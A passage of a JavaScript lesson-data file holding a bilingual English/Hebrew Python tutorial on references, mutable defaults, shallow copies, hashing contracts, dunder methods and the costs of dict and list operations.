window.INFRA = window.INFRA || { lessons: [], glossary: [], scenarios: [] };
window.INFRA.designs = window.INFRA.designs || [];

/* Python for Engineers — core language: data model, iterators/generators/decorators, typing & validation, packaging, stdlib for infra */

INFRA.lessons.push({
  id: "py-data-model",
  track: "python",
  order: 1,
  icon: "🧬",
  level: 2,
  minutes: 18,
  title: { en: "The Python Data Model: Names, Objects, Hashing and How dict/list Really Work", he: "ה-Data Model של Python: שמות, אובייקטים, hashing ואיך dict ו-list עובדים באמת" },
  tldr: {
    en: "In Python every value is a heap object and every variable is just a name (a reference) pointing at one. Assignment never copies; mutation is visible through every name; dict keys must be hashable because a dict is an open-addressing hash table keyed by hash(); and list.append is amortized O(1) because CPython over-allocates.",
    he: "ב-Python כל ערך הוא אובייקט על ה-heap וכל משתנה הוא רק שם (reference) שמצביע עליו. השמה אף פעם לא מעתיקה; שינוי של אובייקט נראה דרך כל השמות שמצביעים עליו; מפתחות של dict חייבים להיות hashable כי dict הוא hash table עם open addressing לפי hash(); ו-list.append הוא O(1) בממוצע (amortized) כי CPython מקצה מראש יותר מקום."
  },
  intro: {
    en: `<p>A support ticket says that a customer opened their dashboard and saw tags that belong to another customer. You restart the workers and the problem is gone. Two days later it's back. The code that builds the tag list is a function of three lines, it has no global variables, and its unit test is green.</p>
<p>The bug is in the first of those lines, and to see it you need to know what Python really does when you write <code>=</code>, pass an argument or put a key in a dict. By the end of this lesson you'll be able to find that bug by reading, explain why some objects can't be dict keys, and tell which line in a loop will be slow before you run it.</p>`,
    he: `<p>ב-ticket מהתמיכה כתוב שלקוח פתח את ה-dashboard שלו וראה תגיות של לקוח אחר. אתה מפעיל מחדש את ה-workers והבעיה נעלמת. יומיים אחר כך היא חוזרת. הקוד שבונה את רשימת התגיות הוא פונקציה של שלוש שורות, אין בו משתנים גלובליים, וה-unit test שלו ירוק.</p>
<p>הבאג נמצא בשורה הראשונה מבין השלוש, וכדי לראות אותו צריך לדעת מה Python עושה באמת כשאתה כותב <code>=</code>, מעביר ארגומנט או שם מפתח ב-dict. בסוף השיעור תדע למצוא את הבאג הזה בקריאה, להסביר למה יש אובייקטים שלא יכולים להיות מפתחות, ולזהות איזו שורה בלולאה תהיה איטית עוד לפני שהרצת אותה.</p>`
  },
  analogy: {
    en: "Objects are packages in a warehouse; variables are sticky labels. 'b = a' does not build a second package, it sticks a second label on the same box. If you open the box through label b and add a sock, label a sees the sock too. A dict is the warehouse's shelf system: the shelf number is computed from the label printed on the box (its hash), so if you could rewrite that label after shelving, nobody would ever find the box again. That is why keys must be immutable.",
    he: "אובייקטים הם חבילות במחסן; משתנים הם מדבקות. 'b = a' לא בונה חבילה שנייה, אלא מדביק מדבקה שנייה על אותה קופסה. אם פתחת את הקופסה דרך המדבקה b והוספת גרב, גם המדבקה a רואה את הגרב. dict הוא מערכת המדפים של המחסן: מספר המדף מחושב מהתווית שמודפסת על הקופסה (ה-hash), ואם היה אפשר לשנות את התווית אחרי שהקופסה כבר על המדף, אף אחד לא היה מוצא אותה שוב. בגלל זה מפתחות חייבים להיות immutable."
  },
  sections: [
    {
      h: { en: "A variable is a name, not a box", he: "משתנה הוא שם, לא קופסה" },
      body: {
        en: `<p>Every object in Python has three things: an <strong>identity</strong> (<code>id(x)</code>, which in CPython is the memory address), a <strong>type</strong> that never changes, and a <strong>value</strong>. A variable is none of these. It is an entry in a namespace dict that maps a name to an object. So assignment only binds a name to an object, and it never copies anything.</p>
<p>In the next session, follow which lines change the list and which lines only move a name:</p>
<pre>&gt;&gt;&gt; a = [1, 2, 3]
&gt;&gt;&gt; b = a              # second name, same object
&gt;&gt;&gt; b.append(4)
&gt;&gt;&gt; a
[1, 2, 3, 4]
&gt;&gt;&gt; a is b, id(a) == id(b)
(True, True)
&gt;&gt;&gt; b = b + [5]        # + builds a NEW list and rebinds b
&gt;&gt;&gt; a is b
False
&gt;&gt;&gt; a += [5]           # += on a list mutates in place (list.__iadd__)</pre>
<p><code>b.append(4)</code> changed the one list that both names point to, so <code>a</code> sees it. <code>b = b + [5]</code> built a second list and moved <code>b</code> to it, so the two names parted. The last line looks almost the same, but <code>+=</code> on a list changes it in place.</p>
<p>Function arguments follow the same rule, which is called "call by sharing". The function gets a new name for the caller's object. If it mutates the object, the caller sees it. If it only rebinds the parameter, the caller doesn't. All of this matters only for types that can be changed:</p>
<table>
<tr><th>Immutable</th><th>Mutable</th></tr>
<tr><td><code>int float bool str bytes tuple frozenset None</code></td><td><code>list dict set bytearray</code>, most class instances</td></tr>
</table>
<p>Two names on one object also explain why Python has two comparisons. <strong><code>is</code></strong> checks identity: is it the same object? <strong><code>==</code></strong> calls <code>__eq__</code>: is it the same value? Mixing them up is dangerous because it often works. Look at what happens to two equal numbers:</p>
<pre>&gt;&gt;&gt; x = int("256"); y = int("256"); x is y
True        # CPython caches small ints: -5..256 (-5..1024 from Python 3.15)
&gt;&gt;&gt; x = int("5000"); y = int("5000"); x is y
False       # two separate objects with equal value
&gt;&gt;&gt; s = "user_id"; t = "user" + "_id"; s is t
True        # identifier-like constants are interned (implementation detail!)</pre>
<p>256 comes from a cache of ready-made objects, and 5000 is created again each time. So use <code>is</code> only for objects that exist once: <code>x is None</code>, your own sentinels, and in rare cases <code>True/False</code>.</p>
<blockquote>⚠️ Production tip: small-int caching and string interning are CPython implementation details, and the cache changed its size in 3.15. Code like <code>if status is 200</code> works in tests and breaks on the first value outside the cache. Since Python 3.8 it also emits a <code>SyntaxWarning</code>: <code>"is" with 'int' literal</code>.</blockquote>
<p>If a default argument is also just a name for an object, how many times is that object created?</p>`,
        he: `<p>לכל אובייקט ב-Python יש שלושה דברים: <strong>identity</strong> (<code>id(x)</code>, שב-CPython הוא כתובת הזיכרון), <strong>type</strong> שלא משתנה אף פעם, ו-<strong>value</strong>. משתנה הוא אף אחד מאלה. הוא רשומה ב-dict של namespace, שממפה שם לאובייקט. לכן השמה רק קושרת שם לאובייקט, והיא אף פעם לא מעתיקה כלום.</p>
<p>בדוגמה הבאה עקוב אילו שורות משנות את ה-list, ואילו רק מזיזות שם:</p>
<pre>&gt;&gt;&gt; a = [1, 2, 3]
&gt;&gt;&gt; b = a              # second name, same object
&gt;&gt;&gt; b.append(4)
&gt;&gt;&gt; a
[1, 2, 3, 4]
&gt;&gt;&gt; a is b, id(a) == id(b)
(True, True)
&gt;&gt;&gt; b = b + [5]        # + builds a NEW list and rebinds b
&gt;&gt;&gt; a is b
False
&gt;&gt;&gt; a += [5]           # += on a list mutates in place (list.__iadd__)</pre>
<p>השורה <code>b.append(4)</code> שינתה את ה-list היחיד ששני השמות מצביעים עליו, ולכן גם <code>a</code> רואה את השינוי. השורה <code>b = b + [5]</code> בנתה list שני והעבירה אליו את <code>b</code>, ומכאן השמות נפרדו. השורה האחרונה נראית כמעט אותו דבר, אבל <code>+=</code> על list משנה אותו במקום.</p>
<p>ארגומנטים של פונקציה עובדים לפי אותו כלל, שנקרא "call by sharing". הפונקציה מקבלת שם חדש לאובייקט של הקורא. אם היא משנה את האובייקט, הקורא רואה את זה. אם היא רק קושרת מחדש את הפרמטר, הקורא לא רואה. כל זה חשוב רק בטיפוסים שאפשר לשנות:</p>
<table>
<tr><th>Immutable</th><th>Mutable</th></tr>
<tr><td><code>int float bool str bytes tuple frozenset None</code></td><td><code>list dict set bytearray</code>, ורוב המופעים של מחלקות</td></tr>
</table>
<p>שני שמות לאובייקט אחד מסבירים גם למה יש ב-Python שתי השוואות. <strong><code>is</code></strong> בודק identity: האם זה אותו אובייקט? <strong><code>==</code></strong> קורא ל-<code>__eq__</code>: האם זה אותו ערך? מסוכן להתבלבל ביניהן כי לעתים קרובות זה עובד. ראה מה קורה לשני מספרים שווים:</p>
<pre>&gt;&gt;&gt; x = int("256"); y = int("256"); x is y
True        # CPython caches small ints: -5..256 (-5..1024 from Python 3.15)
&gt;&gt;&gt; x = int("5000"); y = int("5000"); x is y
False       # two separate objects with equal value
&gt;&gt;&gt; s = "user_id"; t = "user" + "_id"; s is t
True        # identifier-like constants are interned (implementation detail!)</pre>
<p>המספר 256 מגיע מ-cache של אובייקטים מוכנים, ו-5000 נוצר מחדש בכל פעם. לכן משתמשים ב-<code>is</code> רק לאובייקטים שקיימים פעם אחת: <code>x is None</code>, sentinels שלך, ולעתים נדירות <code>True/False</code>.</p>
<blockquote>⚠️ טיפ לפרודקשן: ה-cache של מספרים קטנים וה-interning של מחרוזות הם פרטי מימוש של CPython, וגודל ה-cache השתנה בגרסה 3.15. קוד כמו <code>if status is 200</code> עובר בבדיקות ונשבר בערך הראשון שמחוץ ל-cache. מאז Python 3.8 יש עליו גם <code>SyntaxWarning</code>, בנוסח <code>"is" with 'int' literal</code>.</blockquote>
<p>אם גם ערך ברירת מחדל הוא רק שם לאובייקט, כמה פעמים האובייקט הזה נוצר?</p>`
      }
    },
    {
      h: { en: "Two objects you thought were separate: mutable defaults and shallow copies", he: "שני אובייקטים שחשבת שהם נפרדים: ברירות מחדל mutable ו-shallow copy" },
      body: {
        en: `<p>Once. <strong>Default arguments are evaluated when <code>def</code> runs</strong>, and the result is stored on the function object, in <code>f.__defaults__</code>. If the default is mutable, all the calls share it. Here is the function from the ticket, and then the fix:</p>
<pre>def add_tag(tag, tags=[]):          # BUG: one list for the life of the process
    tags.append(tag)
    return tags

add_tag("a")   # ['a']
add_tag("b")   # ['a', 'b']   &lt;- state leaked from the previous call

def add_tag(tag, tags: list[str] | None = None):   # fix: sentinel
    if tags is None:
        tags = []
    tags.append(tag)
    return tags</pre>
<p>The second call returned <code>'a'</code>, which it never received. In a web worker that runs for days, those two calls are two customers, and the leak lasts until the worker restarts. The unit test calls the function once, so it stays green. The fix uses <code>None</code> as a sentinel and builds the list inside the function, so each call gets its own. A linter finds this for you: it's rule <code>B006</code> in <code>ruff</code>.</p>
<p>Copies hide the same surprise. <code>list(x)</code>, <code>x[:]</code>, <code>x.copy()</code>, <code>dict(d)</code> and <code>copy.copy()</code> are all <em>shallow</em>: you get a new outer container that holds the <em>same</em> inner objects. Look for the inner object that two places share:</p>
<pre>&gt;&gt;&gt; grid = [[0] * 3] * 3        # 3 references to ONE inner list
&gt;&gt;&gt; grid[0][0] = 1; grid
[[1, 0, 0], [1, 0, 0], [1, 0, 0]]
&gt;&gt;&gt; grid = [[0] * 3 for _ in range(3)]   # 3 distinct lists

&gt;&gt;&gt; import copy
&gt;&gt;&gt; cfg = {"limits": {"cpu": "500m"}}
&gt;&gt;&gt; c2 = cfg.copy(); c2["limits"]["cpu"] = "2"
&gt;&gt;&gt; cfg["limits"]["cpu"]
'2'                              # shallow copy shared the inner dict
&gt;&gt;&gt; c3 = copy.deepcopy(cfg)      # fully independent</pre>
<p>In the first grid, one inner list appears three times, so one write shows up in three rows. In the config, the copy got its own outer dict but the same <code>limits</code> dict, and the "copy" changed the original.</p>
<p><code>copy.deepcopy()</code> copies all the levels, and it handles cycles with a memo dict. It's slow, though, and it also tries to copy things you may not want to copy, such as locks and clients, unless the class defines <code>__deepcopy__</code>.</p>
<blockquote>💡 Real world: a config loader returned a cached dict; one request handler "temporarily" overrode <code>cfg["timeouts"]["read"]</code> for a slow tenant. Every later request in that worker got the slow timeout. Return copies (or frozen dataclasses / <code>types.MappingProxyType</code>) from shared caches.</blockquote>
<p>So a mutable object that changes under a second name is a surprise. When that second name is a key in a dict, it's worse: the entry disappears.</p>`,
        he: `<p>פעם אחת. <strong>ערכי ברירת מחדל מחושבים כש-<code>def</code> רץ</strong>, והתוצאה נשמרת על אובייקט הפונקציה, ב-<code>f.__defaults__</code>. אם ברירת המחדל היא mutable, כל הקריאות חולקות אותה. הנה הפונקציה מה-ticket, ואחריה התיקון:</p>
<pre>def add_tag(tag, tags=[]):          # BUG: one list for the life of the process
    tags.append(tag)
    return tags

add_tag("a")   # ['a']
add_tag("b")   # ['a', 'b']   &lt;- state leaked from the previous call

def add_tag(tag, tags: list[str] | None = None):   # fix: sentinel
    if tags is None:
        tags = []
    tags.append(tag)
    return tags</pre>
<p>הקריאה השנייה החזירה <code>'a'</code>, שאף אחד לא העביר לה. ב-worker של שרת web שרץ ימים שלמים, שתי הקריאות האלה הן שני לקוחות, והדליפה נמשכת עד שה-worker עולה מחדש. ה-unit test קורא לפונקציה פעם אחת, ולכן הוא נשאר ירוק. התיקון משתמש ב-<code>None</code> בתור sentinel ובונה את ה-list בתוך הפונקציה, כך שכל קריאה מקבלת אחד משלה. linter ימצא את זה בשבילך: זה כלל <code>B006</code> של <code>ruff</code>.</p>
<p>אותה הפתעה מסתתרת בהעתקות. <code>list(x)</code>, <code>x[:]</code>, <code>x.copy()</code>, <code>dict(d)</code> ו-<code>copy.copy()</code> הן כולן <em>shallow</em>: אתה מקבל מיכל חיצוני חדש שמחזיק את <em>אותם</em> אובייקטים פנימיים. חפש את האובייקט הפנימי ששני מקומות חולקים:</p>
<pre>&gt;&gt;&gt; grid = [[0] * 3] * 3        # 3 references to ONE inner list
&gt;&gt;&gt; grid[0][0] = 1; grid
[[1, 0, 0], [1, 0, 0], [1, 0, 0]]
&gt;&gt;&gt; grid = [[0] * 3 for _ in range(3)]   # 3 distinct lists

&gt;&gt;&gt; import copy
&gt;&gt;&gt; cfg = {"limits": {"cpu": "500m"}}
&gt;&gt;&gt; c2 = cfg.copy(); c2["limits"]["cpu"] = "2"
&gt;&gt;&gt; cfg["limits"]["cpu"]
'2'                              # shallow copy shared the inner dict
&gt;&gt;&gt; c3 = copy.deepcopy(cfg)      # fully independent</pre>
<p>ב-grid הראשון אותו list פנימי מופיע שלוש פעמים, ולכן כתיבה אחת נראית בשלוש שורות. ב-config, ההעתק קיבל dict חיצוני משלו אבל את אותו dict של <code>limits</code>, וה"העתק" שינה את המקור.</p>
<p>הפונקציה <code>copy.deepcopy()</code> מעתיקה את כל הרמות, ומטפלת במעגלים בעזרת memo dict. אבל היא איטית, והיא מנסה להעתיק גם דברים שאולי לא רצית, כמו locks ו-clients, אלא אם המחלקה מגדירה <code>__deepcopy__</code>.</p>
<blockquote>💡 מהשטח: config loader החזיר dict מתוך cache; handler אחד "זמנית" דרס את <code>cfg["timeouts"]["read"]</code> בשביל tenant איטי. כל הבקשות הבאות באותו worker קיבלו את ה-timeout האיטי. מ-cache משותף מחזירים העתק (או frozen dataclass, או <code>types.MappingProxyType</code>).</blockquote>
<p>אובייקט mutable שמשתנה דרך שם שני הוא הפתעה. כשהשם השני הוא מפתח ב-dict זה גרוע יותר: הרשומה נעלמת.</p>`
      }
    },
    {
      h: { en: "What makes a good key: the __eq__ and __hash__ contract", he: "מה הופך אובייקט למפתח טוב: החוזה בין __eq__ ל-__hash__" },
      body: {
        en: `<p>A dict finds a key by its <em>hash</em>, a number computed from the value. That's why only <strong>hashable</strong> objects can be dict keys or set members. An object is hashable if it has a <code>__hash__</code> that never changes during its life, and an <code>__eq__</code> to compare with.</p>
<p>The two methods must agree: <strong>if <code>a == b</code> then <code>hash(a) == hash(b)</code></strong>. The reverse isn't required, because two different values may land on the same hash. That's a collision, and dicts know how to handle it. The behaviours that look strange at first all follow from this contract:</p>
<ul>
<li>A <code>tuple</code> is hashable only if everything inside it is. <code>hash((1, [2]))</code> raises <code>TypeError: unhashable type: 'list'</code>.</li>
<li>If you define <code>__eq__</code> without <code>__hash__</code>, Python sets <code>__hash__ = None</code> and the class becomes unhashable. This is deliberate: the default hash is based on identity, and it would break the contract.</li>
<li>Instances of a plain class hash by identity. That's fine as long as equality is by identity too.</li>
<li><code>@dataclass</code> with <code>eq=True</code> (the default) makes instances unhashable. <code>@dataclass(frozen=True)</code> generates a <code>__hash__</code> from the fields.</li>
</ul>
<p>Here is a class that respects the contract, and then someone who breaks it from outside. Try to guess the last line:</p>
<pre>class Endpoint:
    def __init__(self, host, port):
        self.host, self.port = host, port
    def __eq__(self, other):
        return isinstance(other, Endpoint) and (self.host, self.port) == (other.host, other.port)
    def __hash__(self):
        return hash((self.host, self.port))   # same fields as __eq__
    def __repr__(self):
        return f"Endpoint({self.host!r}, {self.port})"

seen = {Endpoint("db1", 5432)}
Endpoint("db1", 5432) in seen    # True

e = Endpoint("db1", 5432); seen.add(e)
e.port = 6432                    # mutated a key that is already inside the set
e in seen                        # False: it sits in the bucket of the OLD hash</pre>
<p>The object is still in the set, but the set can't find it. The table put the entry in a slot that was derived from the hash at insertion time. After the port changed, the lookup computes a new hash and goes to another slot. This is why keys should be immutable, and why <code>frozen=True</code> is a good habit for small value classes.</p>
<blockquote>⚠️ Production tip: <code>str</code> and <code>bytes</code> hashes are randomized per process (<code>PYTHONHASHSEED</code>) to block hash-flooding DoS attacks. Never persist <code>hash()</code> or use it to shard data across machines; use <code>hashlib</code> (e.g. <code>hashlib.blake2b</code>) or a real consistent-hash function.</blockquote>
<p>You've now met <code>__eq__</code> and <code>__hash__</code>. They belong to a much larger family of methods that Python calls for you.</p>`,
        he: `<p>dict מוצא מפתח לפי ה-<em>hash</em> שלו, מספר שמחושב מהערך. בגלל זה רק אובייקטים <strong>hashable</strong> יכולים להיות מפתחות ב-dict או איברים ב-set. אובייקט הוא hashable אם יש לו <code>__hash__</code> שלא משתנה לאורך כל חייו, ו-<code>__eq__</code> להשוואה.</p>
<p>שתי המתודות חייבות להסכים: <strong>אם <code>a == b</code> אז <code>hash(a) == hash(b)</code></strong>. ההפך לא נדרש, כי שני ערכים שונים יכולים ליפול על אותו hash. זו התנגשות, ו-dict יודע לטפל בה. כל ההתנהגויות שנראות מוזרות בהתחלה נובעות מהחוזה הזה:</p>
<ul>
<li><code>tuple</code> הוא hashable רק אם כל מה שבתוכו hashable. <code>hash((1, [2]))</code> זורק <code>TypeError: unhashable type: 'list'</code>.</li>
<li>אם מגדירים <code>__eq__</code> בלי <code>__hash__</code>, השפה קובעת <code>__hash__ = None</code> והמחלקה הופכת ל-unhashable. זה מכוון: ה-hash הדיפולטי הוא לפי identity, והוא היה שובר את החוזה.</li>
<li>מופעים של מחלקה רגילה עושים hash לפי identity. זה בסדר כל עוד גם השוויון הוא לפי identity.</li>
<li><code>@dataclass</code> עם <code>eq=True</code> (ברירת המחדל) הופך את המופעים ל-unhashable. <code>@dataclass(frozen=True)</code> מייצר <code>__hash__</code> מהשדות.</li>
</ul>
<p>הנה מחלקה שמכבדת את החוזה, ואחריה מישהו ששובר אותו מבחוץ. נסה לנחש את השורה האחרונה:</p>
<pre>class Endpoint:
    def __init__(self, host, port):
        self.host, self.port = host, port
    def __eq__(self, other):
        return isinstance(other, Endpoint) and (self.host, self.port) == (other.host, other.port)
    def __hash__(self):
        return hash((self.host, self.port))   # same fields as __eq__
    def __repr__(self):
        return f"Endpoint({self.host!r}, {self.port})"

seen = {Endpoint("db1", 5432)}
Endpoint("db1", 5432) in seen    # True

e = Endpoint("db1", 5432); seen.add(e)
e.port = 6432                    # mutated a key that is already inside the set
e in seen                        # False: it sits in the bucket of the OLD hash</pre>
<p>האובייקט עדיין בתוך ה-set, אבל ה-set לא מצליח למצוא אותו. הטבלה שמה את הרשומה ב-slot שנגזר מה-hash ברגע ההכנסה. אחרי שה-port השתנה, החיפוש מחשב hash חדש והולך ל-slot אחר. זו הסיבה שמפתחות צריכים להיות immutable, ולכן <code>frozen=True</code> הוא הרגל טוב למחלקות קטנות של ערכים.</p>
<blockquote>⚠️ טיפ לפרודקשן: ה-hash של <code>str</code> ו-<code>bytes</code> אקראי בכל process (<code>PYTHONHASHSEED</code>) כדי לחסום מתקפות DoS של hash flooding. לעולם אל תשמור <code>hash()</code> לדיסק ואל תשתמש בו כדי לחלק מידע בין מכונות; השתמש ב-<code>hashlib</code> (למשל <code>hashlib.blake2b</code>) או בפונקציית consistent hashing אמיתית.</blockquote>
<p>הכרת עכשיו את <code>__eq__</code> ואת <code>__hash__</code>. הן שייכות למשפחה גדולה הרבה יותר של מתודות ש-Python קורא להן בשבילך.</p>`
      }
    },
    {
      h: { en: "Dunder methods: how your object plugs into the language", he: "Dunder methods: איך האובייקט שלך מתחבר לשפה" },
      body: {
        en: `<p>Most Python syntax is short for a call to a special method on the object's <em>type</em>. These methods have double underscores on both sides, so people call them "dunder" methods. When you implement one, your object works with that piece of syntax. Use the table to look up which method stands behind what you write, and what happens when it's missing:</p>
<table>
<tr><th>You write</th><th>Python calls</th><th>Notes</th></tr>
<tr><td><code>repr(x)</code>, REPL, logs, debugger</td><td><code>__repr__</code></td><td>Unambiguous, for developers. Aim for <code>Endpoint('db1', 5432)</code>.</td></tr>
<tr><td><code>str(x)</code>, <code>print</code>, f-strings</td><td><code>__str__</code></td><td>Falls back to <code>__repr__</code>.</td></tr>
<tr><td><code>a == b</code>, <code>hash(a)</code></td><td><code>__eq__</code>, <code>__hash__</code></td><td>Return <code>NotImplemented</code> for unknown types, not <code>False</code>.</td></tr>
<tr><td><code>len(x)</code>, <code>if x:</code></td><td><code>__len__</code>, <code>__bool__</code></td><td>Truthiness uses <code>__bool__</code>, else <code>__len__</code> != 0.</td></tr>
<tr><td><code>for i in x</code></td><td><code>__iter__</code> (then <code>__next__</code>)</td><td>Falls back to <code>__getitem__</code> with 0, 1, 2… (legacy).</td></tr>
<tr><td><code>x[k]</code>, <code>x[k] = v</code>, <code>k in x</code></td><td><code>__getitem__</code>, <code>__setitem__</code>, <code>__contains__</code></td><td><code>in</code> falls back to iterating: O(n).</td></tr>
<tr><td><code>with x as y:</code></td><td><code>__enter__</code>, <code>__exit__</code></td><td><code>__exit__</code> runs on exceptions too; returning True swallows them.</td></tr>
<tr><td><code>f(...)</code></td><td><code>__call__</code></td><td>Callable objects: stateful decorators, strategies.</td></tr>
<tr><td><code>obj.attr</code> miss</td><td><code>__getattr__</code></td><td>Only on lookup failure; <code>__getattribute__</code> runs on every access (slow, rarely needed).</td></tr>
</table>
<p>A small class needs only a few of them to feel like a part of the language. This connection pool supports <code>len()</code>, a <code>for</code> loop and <code>with</code>:</p>
<pre>class Pool:
    def __init__(self, conns): self._conns = list(conns)
    def __len__(self):  return len(self._conns)
    def __iter__(self): return iter(self._conns)
    def __enter__(self): return self
    def __exit__(self, exc_type, exc, tb):
        for c in self._conns: c.close()
        return False                      # don't swallow exceptions
    def __repr__(self): return f"Pool(size={len(self)})"</pre>
<p>With <code>with Pool(conns) as p:</code> the connections are closed even if the block raises, because Python calls <code>__exit__</code> either way. And in a log the pool shows up as <code>Pool(size=8)</code> and not as a memory address.</p>
<p>Python looks for these methods on the type, not on the instance: <code>len(x)</code> calls <code>type(x).__len__(x)</code>. So if you set <code>x.__len__ = ...</code> on one instance, nothing changes.</p>
<p>One more special name is about memory. <code>__slots__ = ("host", "port")</code> removes the <code>__dict__</code> that each instance normally carries. With millions of small objects it saves roughly 40-60% of the memory per object, and a typo such as <code>e.prot = 1</code> raises <code>AttributeError</code> instead of quietly creating a new attribute.</p>
<p>The table mentioned that <code>in</code> can cost O(n). What does it cost on a dict and on a list, and why?</p>`,
        he: `<p>רוב התחביר של Python הוא קיצור לקריאה של מתודה מיוחדת על ה-<em>type</em> של האובייקט. למתודות האלה יש קו תחתון כפול משני הצדדים, ולכן קוראים להן "dunder". כשאתה מממש אחת מהן, האובייקט שלך עובד עם החלק הזה של התחביר. בטבלה אפשר לראות איזו מתודה עומדת מאחורי מה שכתבת, ומה קורה כשהיא חסרה:</p>
<table>
<tr><th>אתה כותב</th><th>Python קורא ל-</th><th>הערות</th></tr>
<tr><td><code>repr(x)</code>, REPL, לוגים, debugger</td><td><code>__repr__</code></td><td>חד-משמעי, בשביל מפתחים. כוון ל-<code>Endpoint('db1', 5432)</code>.</td></tr>
<tr><td><code>str(x)</code>, <code>print</code>, f-strings</td><td><code>__str__</code></td><td>אם אין, נופל ל-<code>__repr__</code>.</td></tr>
<tr><td><code>a == b</code>, <code>hash(a)</code></td><td><code>__eq__</code>, <code>__hash__</code></td><td>לטיפוס לא מוכר מחזירים <code>NotImplemented</code>, לא <code>False</code>.</td></tr>
<tr><td><code>len(x)</code>, <code>if x:</code></td><td><code>__len__</code>, <code>__bool__</code></td><td>אמת/שקר נקבע לפי <code>__bool__</code>, ואם אין, לפי <code>__len__</code> שונה מ-0.</td></tr>
<tr><td><code>for i in x</code></td><td><code>__iter__</code> (ואז <code>__next__</code>)</td><td>אם אין, נופל ל-<code>__getitem__</code> עם 0, 1, 2… (מורשת).</td></tr>
<tr><td><code>x[k]</code>, <code>x[k] = v</code>, <code>k in x</code></td><td><code>__getitem__</code>, <code>__setitem__</code>, <code>__contains__</code></td><td>בלי <code>__contains__</code>, האופרטור <code>in</code> עובר על הכל: O(n).</td></tr>
<tr><td><code>with x as y:</code></td><td><code>__enter__</code>, <code>__exit__</code></td><td><code>__exit__</code> רץ גם כשיש exception; אם הוא מחזיר True, ה-exception נבלע.</td></tr>
<tr><td><code>f(...)</code></td><td><code>__call__</code></td><td>אובייקטים שאפשר לקרוא להם: decorators עם state, strategies.</td></tr>
<tr><td>גישה ל-<code>obj.attr</code> שלא קיים</td><td><code>__getattr__</code></td><td>רק כשהחיפוש נכשל; <code>__getattribute__</code> רץ בכל גישה (איטי, כמעט אף פעם לא צריך).</td></tr>
</table>
<p>מחלקה קטנה צריכה רק כמה מהן כדי להרגיש כמו חלק מהשפה. ה-connection pool הזה תומך ב-<code>len()</code>, בלולאת <code>for</code> וב-<code>with</code>:</p>
<pre>class Pool:
    def __init__(self, conns): self._conns = list(conns)
    def __len__(self):  return len(self._conns)
    def __iter__(self): return iter(self._conns)
    def __enter__(self): return self
    def __exit__(self, exc_type, exc, tb):
        for c in self._conns: c.close()
        return False                      # don't swallow exceptions
    def __repr__(self): return f"Pool(size={len(self)})"</pre>
<p>כשכותבים <code>with Pool(conns) as p:</code> החיבורים נסגרים גם אם הבלוק זורק, כי Python קורא ל-<code>__exit__</code> בכל מקרה. ובתוך log ה-pool מופיע בתור <code>Pool(size=8)</code> ולא בתור כתובת בזיכרון.</p>
<p>החיפוש אחרי המתודות האלה נעשה על ה-type, לא על המופע: <code>len(x)</code> קורא ל-<code>type(x).__len__(x)</code>. לכן אם תכתוב <code>x.__len__ = ...</code> על מופע אחד, שום דבר לא ישתנה.</p>
<p>עוד שם מיוחד אחד קשור לזיכרון. <code>__slots__ = ("host", "port")</code> מבטל את ה-<code>__dict__</code> שכל מופע סוחב בדרך כלל. כשיש מיליוני אובייקטים קטנים זה חוסך בערך 40-60% מהזיכרון לאובייקט, ושגיאת כתיב כמו <code>e.prot = 1</code> זורקת <code>AttributeError</code> במקום ליצור בשקט שדה חדש.</p>
<p>בטבלה ראינו ש-<code>in</code> יכול לעלות O(n). כמה הוא עולה על dict ועל list, ולמה?</p>`
      }
    },
    {
      h: { en: "What a line costs: inside dict and list", he: "כמה עולה שורה: מה יש בתוך dict ו-list" },
      body: {
        en: `<p>A <strong>dict</strong> in CPython (the "compact dict", since 3.6) is two arrays. One is a sparse table of <em>indices</em>. The other is a dense array of <em>entries</em>, <code>(hash, key, value)</code>, in insertion order. To find a key, Python computes <code>hash(key)</code>, uses its low bits as a slot in the indices table, and follows that slot to an entry. There it compares the stored hash, and then the key itself with <code>==</code>.</p>
<p>If another key already holds the slot, Python tries other slots in a scrambled order. This is called open addressing (the alternative, chaining, keeps a list in each slot). When the table is about 2/3 full it grows and everything is inserted again. That single step is O(n), but it's rare enough to keep the average at O(1).</p>
<p>Three things follow from this structure:</p>
<ul>
<li>Insertion order is a <strong>language guarantee since Python 3.7</strong>. In 3.6 it was only a side effect of the dense entries array.</li>
<li>Deleting leaves a "dummy" slot, so that searches which passed through it still work. After many deletes and inserts, a dict can be larger than its content.</li>
<li>A <code>set</code> is a similar hash table with keys only, and it doesn't promise any order.</li>
</ul>
<p>A <strong>list</strong> is simpler: an array of pointers, 8 bytes each on a 64-bit machine. When it fills up, CPython allocates about 1/8 more than it needs, plus a constant. You can watch it happen. The command prints the length and the size in bytes, and only when the size changes:</p>
<pre>$ python -c "import sys; l=[]; [print(len(l), sys.getsizeof(l)) or l.append(0) for _ in range(18)]" | uniq -f1
0 56       # empty list object header
1 88       # capacity 4
5 120      # capacity 8
9 184      # capacity 16
17 248     # capacity 24   (CPython 3.12, 64-bit)</pre>
<p>Between the jumps, <code>append</code> only writes into free space. That's what <strong>amortized O(1)</strong> means: one append in a while is expensive, and the average is constant. <code>insert(0, x)</code> gets no such help. It must move every pointer one place, each time, so it's O(n).</p>
<p>This table collects the costs you'll need most. The right column is where people get hurt:</p>
<table>
<tr><th>Operation</th><th>Average</th><th>Watch out</th></tr>
<tr><td><code>list.append / pop()</code></td><td>O(1) amortized</td><td>Occasional O(n) resize</td></tr>
<tr><td><code>list.insert(0,x) / pop(0) / remove(x)</code></td><td>O(n)</td><td>Use <code>collections.deque</code> for queues: O(1) both ends</td></tr>
<tr><td><code>x in list</code>, <code>list.index</code></td><td>O(n)</td><td>Convert to <code>set</code> if you check membership in a loop</td></tr>
<tr><td><code>list[i]</code>, <code>len()</code></td><td>O(1)</td><td></td></tr>
<tr><td><code>list[a:b]</code></td><td>O(b-a)</td><td>Slicing copies</td></tr>
<tr><td><code>list.sort() / sorted()</code></td><td>O(n log n)</td><td>Timsort (Powersort merge policy in 3.11+), stable, O(n) on sorted runs</td></tr>
<tr><td><code>dict/set get, set, in, del</code></td><td>O(1)</td><td>O(n) worst case on pathological collisions</td></tr>
<tr><td><code>heapq.heappush / heappop</code></td><td>O(log n)</td><td>Min-heap only; negate for max</td></tr>
<tr><td><code>str += str</code> in a loop</td><td>O(n) each</td><td>Use <code>"".join(parts)</code></td></tr>
</table>
<blockquote>💡 Real world: a dedupe job did <code>if event_id not in seen_list</code> over 2M events: about 2 trillion comparisons, 40 minutes. Switching <code>seen_list</code> to a <code>set</code> made it 3 seconds. Most "Python is slow" tickets are an O(n) operation inside a loop.</blockquote>
